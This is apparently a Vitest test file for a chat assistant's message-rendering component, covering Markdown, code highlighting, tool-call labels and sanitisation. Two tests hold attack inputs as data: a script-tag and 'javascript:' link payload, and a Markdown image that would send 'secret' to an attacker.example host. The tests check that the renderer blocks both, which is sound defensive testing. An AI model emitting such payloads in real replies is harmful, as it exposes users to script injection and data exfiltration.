import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";

import { Message } from "@/components/message";
import { loadHighlighting } from "@/hooks/use-highlighting";
import type { ChatMessage, ChatPart, ToolPart } from "@/lib/chat-message";

function render(message: Partial<ChatMessage>, active = false) {
  return renderToStaticMarkup(
    <Message
      message={{ id: "m", role: "assistant", parts: [], ...message }}
      active={active}
    />,
  );
}

const text = (text: string): ChatPart => ({ type: "text", text });

type CallState = {
  state: ToolPart["state"];
  output?: unknown;
  errorText?: string;
};

const call = (rest: CallState) =>
  ({
    type: "tool-calculator",
    toolCallId: "t",
    input: { expression: "1 / 0" },
    ...rest,
  }) as ToolPart;

describe("Message", () => {
  it("shows a user's text as typed, not as Markdown", () => {
    const markup = render({ role: "user", parts: [text("**hi**")] });

    expect(markup).toContain("**hi**");
  });

  it("shows WorkBot's text as Markdown", () => {
    expect(render({ parts: [text("**hi**")] })).toMatch(/<strong[^>]*>hi</);
  });

  it("highlights code blocks and gives them a copy button", async () => {
    await loadHighlighting();
    const markup = render({ parts: [text("```js\nconst a = 1;\n```")] });

    expect(markup).toContain('<span class="hljs-keyword">const</span>');
    expect(markup).toContain('aria-label="Copy code"');
  });

  it("leaves code plain while the reply streams", async () => {
    await loadHighlighting();
    const markup = render({ parts: [text("```js\nconst a = 1;\n```")] }, true);

    expect(markup).toContain("const a = 1;");
    expect(markup).not.toContain("hljs-");
  });

  it("shows an object in a tool's input as JSON", () => {
    const part = {
      ...call({ state: "input-available" }),
      input: { a: { b: 1 } },
    };

    expect(render({ parts: [part as ToolPart] })).not.toContain(
      "[object Object]",
    );
  });

  it("renders no raw HTML and no javascript: links", () => {
    const markup = render({
      parts: [text("<script>alert(1)</script>\n\n[x](javascript:alert(1))")],
    });

    expect(markup).not.toContain("<script");
    expect(markup).not.toContain("javascript:");
  });

  it("shows an image's text without loading it", () => {
    const markup = render({
      parts: [text("![a chart](https://attacker.example/?d=secret)")],
    });

    expect(markup).toContain("a chart");
    expect(markup).not.toContain("attacker.example");
  });

  it.each([null, "441", {}])(
    "survives the damaged tool result %j",
    (output) => {
      const markup = render({
        parts: [call({ state: "output-available", output })],
      });

      expect(markup).toContain("Failed");
    },
  );

  it("says when a reply was cut short", () => {
    const message = { parts: [text("Hel")] };

    expect(render(message)).not.toContain("cut short");
    expect(render({ ...message, metadata: { cutShort: true } })).toContain(
      "cut short",
    );
  });

  it("says when a reply was written without memories", () => {
    const message = { parts: [text("Hi")] };

    expect(render(message)).not.toContain("memories");
    expect(
      render({ ...message, metadata: { memoryUnavailable: true } }),
    ).toContain("reach its memories");
  });

  it.each<[string, CallState, boolean, string[]]>([
    ["a running call", { state: "input-available" }, true, ["Running"]],
    ["a stopped call", { state: "input-available" }, false, ["Stopped"]],
    [
      "a finished call",
      { state: "output-available", output: { ok: true, output: "42" } },
      false,
      ["Done", "42"],
    ],
    [
      "a refused call",
      { state: "output-available", output: { ok: false, error: "No zero" } },
      false,
      ["Failed", "No zero"],
    ],
    [
      "a call with invalid input",
      { state: "output-error", errorText: "Bad input" },
      false,
      ["Failed", "Bad input"],
    ],
  ])("labels %s", (_, part, active, expected) => {
    const markup = render({ parts: [call(part)] }, active);

    for (const shown of ["calculator", "1 / 0", ...expected]) {
      expect(markup).toContain(shown);
    }
  });
});
